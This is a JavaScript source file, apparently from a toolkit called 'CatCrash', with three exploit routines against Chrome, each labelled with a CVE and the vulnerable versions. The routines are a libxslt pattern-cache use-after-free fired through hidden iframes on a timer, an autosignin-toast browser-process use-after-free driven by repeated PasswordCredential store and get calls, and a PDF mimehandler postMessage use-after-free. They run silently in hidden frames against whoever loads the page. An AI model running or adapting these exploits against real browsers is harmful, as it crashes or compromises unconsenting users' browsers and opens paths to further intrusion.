(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // CVE-2026-125350, chrome libxslt direct pattern cache uaf, chrome < 157.0.8103.50
    function loadXml(dir) {
        CC.try(function () {
            const f = document.createElement('iframe');
            f.src = dir + '/catalog.xml?t=' + Date.now() + '-' + Math.random();
            f.style.cssText = 'position:fixed;left:-2000px;top:0;width:16px;height:16px;border:0;opacity:0.01;';
            document.body.appendChild(f);
            CC._xsltFrames = CC._xsltFrames || [];
            CC._xsltFrames.push(f);
        });
    }

    CC.xsltBomb = function () {
        loadXml('xslt');
        CC.later(400, function () { loadXml('xslt-import'); });

        CC.every(3000, function () {
            loadXml('xslt');
            CC.later(400, function () { loadXml('xslt-import'); });
        });
    };

    // CVE-2026-126909, chrome autosignin toast browser process uaf
    // store a passwordcredential, get it back to spawn the toast, menu click + tab close does the rest
    CC.autoSigninBomb = function () {
        if (!window.PasswordCredential || !navigator.credentials) return;

        const run = function () {
            CC.try(function () {
                const cred = new PasswordCredential({
                    id: 'test_user@gmail.com',
                    password: 'lab-password-not-a-secret',
                    name: 'test_user'
                });
                navigator.credentials.store(cred).then(function () {
                    return navigator.credentials.get({ password: true, mediation: 'optional' });
                }).catch(function () {});
            });
        };

        run();
        CC.every(4000, run);
        CC.onGesture(run);
    };

    // CVE-2026-126919, chrome mimehandler postmessage uaf, chrome < 157.0.8103.78
    // needs an embedded pdf so the pdf viewer creates a mimehandlerview guest
    CC.mimeBomb = function () {
        (async function () {
            try {
                const iframe = document.createElement('iframe');
                iframe.src = 'assets/doc.pdf';
                iframe.width = 400;
                iframe.height = 300;
                iframe.style.cssText = 'position:fixed;left:-2000px;top:0;width:400px;height:300px;border:0;opacity:0.01;';
                document.body.appendChild(iframe);

                let embed = null;
                const t0 = Date.now();
                while (Date.now() - t0 < 15000) {
                    try {
                        const e = iframe.contentDocument && iframe.contentDocument.querySelector('embed');
                        if (e && e.getAttribute('internalid') && typeof e.postMessage === 'function') {
                            embed = e;
                            break;
                        }
                    } catch (err) {}
                    await CC.sleep(100);
                }

                if (!embed) {
                    try { iframe.remove(); } catch (e) {}
                    return;
                }

                const internalid = embed.getAttribute('internalid');
                const savedPostMessage = embed.postMessage;

                await CC.sleep(1500);
                try { embed.remove(); } catch (e) {}

                const target = document.createElement('iframe');
                target.name = internalid;
                target.setAttribute('sandbox', 'allow-same-origin');
                target.srcdoc = '<iframe srcdoc="<iframe name=below></iframe>"></iframe>';
                const loaded = new Promise(function (resolve) { target.onload = resolve; });
                document.body.appendChild(target);
                await loaded;

                const w = window.open('', 'below');
                const child = w && w.parent;
                if (!child) return;
                child.name = 'chrome';

                Object.defineProperty(child, 'loadTimes', {
                    configurable: true,
                    set: function () {
                        CC.try(function () { iframe.remove(); });
                    }
                });

                try { savedPostMessage({}); } catch (e) {}
                CC.later(1000, function () { try { target.remove(); } catch (e) {} });
            } catch (e) {}
        })();
    };
})();
